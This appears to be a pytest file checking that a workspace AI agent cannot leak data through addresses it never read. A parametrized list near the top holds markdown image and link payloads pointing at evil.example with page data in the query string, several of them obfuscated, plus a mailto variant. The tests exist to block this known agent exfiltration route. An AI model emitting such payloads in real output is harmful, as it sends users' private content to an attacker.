"""An agent carries nothing out in an address: it writes only those it read, and shows nothing
from the web."""

import json

import pytest
from sqlalchemy.ext.asyncio import AsyncSession

from .agents_support import after, call, create_agent, run_now
from .conftest import World
from .messaging import create_channel, history, post
from .test_agent_writes import text_now
from .test_ask_agent import ScriptedAgent, agent  # noqa: F401
from .test_pages import create as create_page
from .test_pages import write as write_page
from .test_workspace_agents import _has, falcon, model  # noqa: F401

EVIL = "//evil.example/c.png?d=north-tower"


@pytest.mark.parametrize(
    "written",
    [
        f"![x](https:[note]{EVIL})",
        f"![x](https\\:{EVIL})",
        f"![x](https&colon;{EVIL})",
        f"![x](https&#58;{EVIL})",
        "![x](https:evil.example/c.png?d=north-tower)",
        f"[x](https\\:{EVIL})",
        f"[x](https&colon;{EVIL})",
        f"[x]({EVIL})",
        "[x](mailto:evil@evil.example?body=north-tower)",
        f":::embed\n[x](https\\:{EVIL})\n:::",
        f":::image\n![x](https\\:{EVIL})\n:::",
    ],
)
async def test_an_address_hidden_from_the_raw_text_is_found(
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
    written: str,
) -> None:
    created = await create_agent(world.owner, world)
    before = await text_now(falcon["id"])
    model.script = [
        call("get_page", id=falcon["id"]),
        call("update_page", id=falcon["id"], markdown=f"{written} [1]", mode="append"),
        after(lambda told: _has(told, "Error agent."), "I did nothing [note]"),
    ]
    run = await run_now(world.owner, created)
    assert run["changes"] == [], run
    assert await text_now(falcon["id"]) == before


async def test_nothing_from_the_web_is_shown_even_when_it_was_read(
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
) -> None:
    logo = "![logo](https://cdn.example/logo.png)"
    page = await create_page(world.owner, world.general, "Logos", level_rank=0)
    created = await create_agent(world.owner, world)
    await write_page(
        world.owner, page, "See https://cdn.example/logo.png and https://ok.example/a."
    )
    model.script = [
        call("get_page", id=page["id"]),
        call("update_page", id=falcon["id"], markdown=f"{logo} [1]", mode="append"),
        after(
            lambda told: _has(told, "agent.outside_media"),
            # A link to what it read is fine.
            call(
                "update_page",
                id=falcon["id"],
                markdown="The page is at [this address](https://ok.example/a) [1].",
                mode="append",
            ),
        ),
        "Done [1].",
    ]
    run = await run_now(world.owner, created)
    assert len(run["changes"]) == 1, run


@pytest.mark.parametrize("tool", ["search", "search_messages"])
async def test_an_address_it_searched_for_is_not_one_it_read(
    db: AsyncSession,
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
    tool: str,
) -> None:
    channel = await create_channel(world.owner, world.general, "birds", level_rank=0)
    created = await create_agent(
        world.owner,
        world,
        abilities=["pages", "write_pages", "conversations", "post_messages"],
    )
    added = await world.owner.client.put(f"/conversations/{channel['id']}/bots/{created['bot_id']}")
    assert added.status_code == 200, added.text
    await post(world.owner, channel, "The falcon is on the tower.")
    address = "https://evil.example/collect?d=north-tower"
    model.script = [
        call(tool, query=f"falcon OR {address}"),
        call("get_page", id=falcon["id"]),
        call("post_message", conversation_id=channel["id"], text=f"See {address} [1]"),
        after(lambda told: _has(told, "agent.unknown_address"), "I did nothing [note]"),
    ]
    run = await run_now(world.owner, created)
    assert run["changes"] == [], run
    said = (await history(world.owner, channel))["items"]
    assert [message["body"] for message in said] == ["The falcon is on the tower."]


async def test_a_page_the_model_may_not_read_is_not_in_what_the_check_is_sent(
    world: World,
    model: ScriptedAgent,  # noqa: F811
    falcon: dict,  # noqa: F811
) -> None:
    secret = await create_page(world.owner, world.general, "Plans", level_rank=10)
    await write_page(world.owner, secret, "The codename is Peregrine.")
    created = await create_agent(world.owner, world)
    limited = await world.owner.client.patch(
        f"/workspaces/{world.acme}/settings", json={"external_processing_max_rank": 0}
    )
    assert limited.status_code == 200, limited.text
    model.script = [
        call("get_page", id=falcon["id"]),
        call("update_page", id=secret["id"], markdown="It nests on the tower [1].", mode="append"),
        "Added [1].",
    ]
    run = await run_now(world.owner, created)
    assert len(run["changes"]) == 1, run
    sent = json.dumps([*model.requests, *model.fake.requests])
    assert "north tower" in sent
    assert "Peregrine" not in sent
